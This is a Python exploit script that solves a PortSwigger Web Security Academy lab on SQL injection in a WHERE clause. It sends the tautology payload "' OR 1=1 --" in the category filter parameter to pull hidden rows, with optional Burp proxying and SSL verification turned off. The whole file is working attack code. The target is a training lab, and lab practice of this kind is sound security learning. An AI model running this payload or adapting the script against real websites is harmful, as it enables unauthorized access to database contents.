# python sql_injection_solution_1.py -t https://0ae50025040810c0803c7642001200e4.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def exploit(self):
        sqli_payload = "Clothing, shoes and accessories' OR 1=1 --"
        url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
        url = self.url + f'/filter?category={url_encode_sqli_payload}'

        res = self.session.get(url)
        return res.text

def main():
    parser = argparse.ArgumentParser(description="Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)

    results = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()
